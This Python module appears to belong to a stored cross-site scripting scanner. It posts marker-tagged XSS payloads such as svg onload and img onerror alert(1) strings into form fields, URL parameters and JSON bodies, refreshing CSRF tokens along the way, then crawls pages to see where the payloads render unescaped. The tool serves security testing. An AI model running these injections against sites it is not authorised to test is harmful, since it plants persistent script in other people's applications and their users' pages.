from __future__ import annotations

import re

from . import detect, params, payloads, waf


_STORE_SHAPES = (
    '"><img src=x id={mk} onerror=alert(1)>',
    "'><img src=x id={mk} onerror=alert(1)>",
    '</textarea><svg id={mk} onload=alert(1)>',
    '</title><svg id={mk} onload=alert(1)>',
    '</script><svg id={mk} onload=alert(1)>',
    '<svg id={mk} onload=alert(1)>',
    '" onmouseover=alert(1) id={mk} x="',
    "' onmouseover=alert(1) id={mk} x='",
    'javascript:alert(1)//{mk}',
    "';alert(1)//{mk}",
    '`;alert(1)//{mk}',
    '{mk}"><svg onload=alert(1)>',
)


def _store_payloads():
    out = []
    for shape in _STORE_SHAPES:
        mk = payloads.marker()
        out.append((mk, shape.format(mk=mk)))
    return out


def _field_value(name, values):
    if values and values.get(name):
        return values[name]
    return "1"


def inject(client, get_targets, forms, json_forms=None, max_inject=0):
    sent = []

    def full():
        return bool(max_inject) and len(sent) >= max_inject
    for form in forms or []:
        action = form["action"]
        fields = form["fields"]
        values = form.get("values")
        multipart = bool(form.get("multipart"))
        for name in fields:
            for mk, pay in _store_payloads():
                if full():
                    return sent
                body = {f: (pay if f == name else _field_value(f, values))
                        for f in fields}
                try:
                    client.post(action, body, multipart=multipart)
                except Exception:
                    continue
                sent.append({"marker": mk, "payload": pay, "source_url": action,
                             "param": name, "source_method": "POST"})
    for url in get_targets or []:
        for name in params.injectable(url):
            for mk, pay in _store_payloads():
                if full():
                    return sent
                try:
                    client.get(params.set_param(url, name, pay))
                except Exception:
                    continue
                sent.append({"marker": mk, "payload": pay, "source_url": url,
                             "param": name, "source_method": "GET"})
    for form in json_forms or []:
        action = form["action"]
        fields = form["fields"]
        values = form.get("values")
        for name in fields:
            for mk, pay in _store_payloads():
                if full():
                    return sent
                body = {f: (pay if f == name else _field_value(f, values))
                        for f in fields}
                try:
                    client.post_json(action, body)
                except Exception:
                    continue
                sent.append({"marker": mk, "payload": pay, "source_url": action,
                             "param": name, "source_method": "POST-JSON"})
    return sent


def harvest(client, pages, sent, max_pages=200):
    findings = []
    index = {s["marker"]: s for s in sent}
    seen = set()
    for page in list(pages)[:max_pages]:
        try:
            resp = client.get(page)
        except Exception:
            continue
        if waf.blocked(resp):
            continue
        try:
            body = resp.text
        except Exception:
            continue
        for mk, s in index.items():
            if mk not in body:
                continue
            if not detect.payload_lands(body, s["payload"]):
                continue
            key = (s["source_url"], s["param"], page)
            if key in seen:
                continue
            seen.add(key)
            findings.append({
                "url": page,
                "param": s["param"],
                "method": "STORED",
                "context": "html",
                "contexts": ["html"],
                "char_map": "",
                "status": getattr(resp, "status_code", 0),
                "payload": s["payload"],
                "working_payloads": [s["payload"]],
                "evidence": detect.evidence(body, mk),
                "severity": "high",
                "how": "stored",
                "source_url": s["source_url"],
                "source_method": s["source_method"],
                "verified": False,
            })
    return findings


TOKEN_RE = re.compile(r"csrf|token|nonce|jeton|authenticity|captcha|viewstate|"
                      r"eventvalidation", re.IGNORECASE)
TRACE_ENDPOINTS = 600
TRACE_FLOWS = 12
TRACE_PAGES = 600


def _form_state(client, form):
    values = dict(form.get("values") or {})
    opts = dict(form.get("options") or {})
    if form.get("page"):
        from . import crawl
        fresh = crawl.fresh_values(client, form["page"], form["action"], form["fields"])
        if fresh:
            opts.update(fresh.pop("\x00options", {}))
            values.update(fresh)
    return values, opts


def _post(client, form, body):
    try:
        client.post(form["action"], body, multipart=bool(form.get("multipart")))
        return True
    except Exception:
        return False


def trace(client, get_targets, forms):
    sent = []
    for form in list(forms or [])[:TRACE_ENDPOINTS]:
        fields = form["fields"]
        values, opts = _form_state(client, form)
        free = [f for f in fields if not TOKEN_RE.search(f) and f not in opts]
        base = {f: _field_value(f, values) for f in fields}
        meta = {"source_url": form["action"], "source_method": "POST",
                "form_fields": list(fields), "form_values": dict(base),
                "multipart": bool(form.get("multipart")), "page": form.get("page")}
        for name in free:
            mk = payloads.marker()
            body = dict(base)
            body[name] = mk
            if _post(client, form, body):
                sent.append(dict(meta, marker=mk, param=name))
        loose = [f for f in free if not (values or {}).get(f)]
        if len(loose) > 1:
            body = dict(base)
            marks = {}
            for name in loose:
                marks[name] = payloads.marker()
                body[name] = marks[name]
            if _post(client, form, body):
                for name, mk in marks.items():
                    sent.append(dict(meta, marker=mk, param=name))
    for url in list(get_targets or [])[:TRACE_ENDPOINTS]:
        names = params.injectable(url)
        for name in names:
            mk = payloads.marker()
            try:
                client.get(params.set_param(url, name, mk))
            except Exception:
                continue
            sent.append({"marker": mk, "source_url": url, "param": name,
                         "source_method": "GET"})
        if len(names) > 1:
            u = url
            marks = {}
            for name in names:
                marks[name] = payloads.marker()
                u = params.set_param(u, name, marks[name])
            try:
                client.get(u)
            except Exception:
                continue
            for name, mk in marks.items():
                sent.append({"marker": mk, "source_url": url, "param": name,
                             "source_method": "GET"})
    return sent


def _send_one(client, s, value):
    if s["source_method"] == "POST":
        body = dict(s["form_values"])
        if s.get("page"):
            body.update({k: v for k, v in _form_state(
                client, {"action": s["source_url"], "fields": s["form_fields"],
                         "page": s["page"], "values": body})[0].items()
                if TOKEN_RE.search(k)})
        body[s["param"]] = value
        try:
            client.post(s["source_url"], body, multipart=bool(s.get("multipart")))
            return True
        except Exception:
            return False
    try:
        client.get(params.set_param(s["source_url"], s["param"], value))
        return True
    except Exception:
        return False


def _finding(page, s, resp, body, payload, mk, working):
    f = {"url": page, "param": s["param"], "method": "STORED", "context": "html",
         "contexts": ["html"], "char_map": "", "status": getattr(resp, "status_code", 0),
         "payload": payload, "working_payloads": list(working),
         "evidence": detect.evidence(body, mk), "severity": "high" if working else "low",
         "how": "stored" if working else "stored-reflection",
         "source_url": s["source_url"], "source_method": s["source_method"],
         "verified": False}
    if s["source_method"] == "POST":
        f["form_fields"] = list(s["form_fields"])
        f["form_values"] = dict(s["form_values"])
        f["multipart"] = bool(s.get("multipart"))
    if not working:
        f["note"] = ("deger saklaniyor ve baska bir istekte geri yaziliyor; denenen yukler "
                     "kacislandi ya da yerine oturmadi, elle incele")
    return f


def _lands(resp, body, pay, mk):
    try:
        ct = resp.headers.get("Content-Type", "")
    except Exception:
        ct = ""
    ctxs = {r["context"] for r in detect.reflections(body, mk, ct)}
    ctxs.discard("encoded")
    if "<" in pay:
        return detect.payload_lands(body, pay, "html")
    return any(detect.payload_lands(body, pay, c) for c in ctxs if c != "html")


def follow(client, pages, sent, max_pages=TRACE_PAGES):
    index = {s["marker"]: s for s in sent}
    flows = {}
    for page in list(pages)[:max_pages]:
        try:
            resp = client.get(page)
            body = resp.text
        except Exception:
            continue
        if waf.blocked(resp) or not body or "xq" not in body:
            continue
        for mk, s in index.items():
            if mk in body and mk not in page:
                flows.setdefault((s["source_url"], s["param"], s["source_method"]), (s, page))
    findings = []
    for (s, page) in list(flows.values())[:TRACE_FLOWS]:
        working = []
        last = None
        best = None
        for mk, pay in _store_payloads():
            if not _send_one(client, s, pay):
                continue
            try:
                resp = client.get(page)
                body = resp.text
            except Exception:
                continue
            if mk in body:
                last = (resp, body, pay, mk)
                if _lands(resp, body, pay, mk):
                    if not working:
                        best = last
                    working.append(pay)
                    if len(working) >= 3:
                        break
        if working:
            findings.append(_finding(page, s, best[0], best[1], working[0], best[3], working))
        elif last is not None:
            findings.append(_finding(page, s, last[0], last[1], last[2], last[3], []))
    return findings, flows


def run(client, get_targets, forms, pages, max_pages=200, json_forms=None, max_inject=0):
    marks = trace(client, get_targets, forms)
    findings, flows = follow(client, pages, marks, max_pages=max(max_pages, TRACE_PAGES))
    done = {(k[0], k[1]) for k in flows}
    sent = inject(client, get_targets, forms, json_forms=json_forms, max_inject=max_inject)
    for f in harvest(client, pages, sent, max_pages=max_pages):
        if (f["source_url"], f["param"]) not in done:
            findings.append(f)
    return findings, marks + sent
